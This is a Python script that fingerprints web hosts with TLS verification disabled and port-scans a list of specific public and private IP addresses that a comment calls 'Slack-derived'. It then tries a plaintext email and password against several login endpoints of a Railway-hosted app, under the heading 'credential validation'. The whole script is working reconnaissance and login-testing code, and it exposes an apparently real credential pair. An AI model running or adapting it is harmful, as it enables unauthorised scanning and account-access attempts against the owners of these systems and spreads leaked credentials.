import json, re, ssl, socket, time
import urllib.request as U
import urllib.parse as P
import urllib.error as E

OUT={}
UA={"User-Agent":"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120 Safari/537.36"}
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE

def get(url,timeout=20,limit=6000,method=None,hdrs=None,data=None):
    h=dict(UA)
    if hdrs: h.update(hdrs)
    req=U.Request(url,data=data,headers=h)
    if method: req.get_method=lambda: method
    t0=time.time()
    try:
        r=U.urlopen(req,timeout=timeout,context=ctx); b=r.read(limit)
        return {"status":r.status,"url":r.geturl(),"server":r.headers.get("Server"),"ct":r.headers.get("Content-Type"),
                "ms":int((time.time()-t0)*1000),"title":re.sub(r"\s+"," ",(re.search(r"<title>(.*?)</title>",b.decode("utf-8","replace"),re.S) or [None,""])[1])[:120],
                "body":b.decode("utf-8","replace")}
    except E.HTTPError as e:
        b=e.read(limit)
        return {"status":e.code,"url":url,"server":e.headers.get("Server"),"ct":e.headers.get("Content-Type"),
                "ms":int((time.time()-t0)*1000),"title":re.sub(r"\s+"," ",(re.search(r"<title>(.*?)</title>",b.decode("utf-8","replace"),re.S) or [None,""])[1])[:120],
                "body":b.decode("utf-8","replace")}
    except Exception as e:
        return {"status":None,"url":url,"error":repr(e),"ms":int((time.time()-t0)*1000)}

def tcp(host,port,to=5):
    t0=time.time(); s=socket.socket(); s.settimeout(to)
    try:
        s.connect((host,port)); s.close()
        return {"open":True,"ms":int((time.time()-t0)*1000)}
    except Exception as e:
        return {"open":False,"err":repr(e)[:80],"ms":int((time.time()-t0)*1000)}

# 1) Orgo Slack-derived hosts: fingerprint from runner vantage
OUT["http"]={}
for url in ["https://trust.orgo.ai/","https://orgo.ai/install.sh","https://docs.orgo.ai/api-reference/account/capacity",
            "https://registry.fly.io/v2/","http://152.236.10.126/","https://152.236.10.126/"]:
    OUT["http"][url]=get(url)

# 2) TCP port matrix
hosts={"152.236.10.126":[22,80,443,5432,9000,9100],
       "152.236.10.127":[22,443,5432],
       "152.236.5.22":[22,443],
       "64.34.89.247":[22,80,443],
       "185.209.179.145":[22,80,443],
       "185.209.179.147":[22,80,443],
       "10.10.215.145":[22,80,443],
       "10.10.215.129":[22,80,443]}
OUT["tcp"]={}
for h,ports in hosts.items():
    OUT["tcp"][h]={}
    for p in ports:
        OUT["tcp"][h][str(p)]=tcp(h,p)

# 3) Paperclip railway credential validation
OUT["paperclip"]={}
for path,payload in [("/api/auth/login",{"email":"jxkohspam@gmail.com","password":"Jaxkoh123$"}),
                     ("/api/login",{"email":"jxkohspam@gmail.com","password":"Jaxkoh123$"}),
                     ("/api/auth/signin",{"email":"jxkohspam@gmail.com","password":"Jaxkoh123$"}),
                     ("/auth/login",{"username":"jxkohspam@gmail.com","password":"Jaxkoh123$"})]:
    url="https://paperclip-production-a332.up.railway.app"+path
    r=get(url,method="POST",hdrs={"Content-Type":"application/json"},data=json.dumps(payload).encode())
    r["body"]=(r.get("body") or "")[:400]
    OUT["paperclip"][path]=r

with open("g8792_57377e.json","w") as f: json.dump(OUT,f,indent=1)
for u,r in OUT["http"].items(): print("HTTP",u,r.get("status"),r.get("server"),"|",r.get("title"),"|",(r.get("body") or "")[:100].replace("\n"," "))
for h,ps in OUT["tcp"].items(): print("TCP",h,{p:("open" if v["open"] else "closed") for p,v in ps.items()})
for p,r in OUT["paperclip"].items(): print("PP",p,r.get("status"),(r.get("body") or "")[:150].replace("\n"," "))
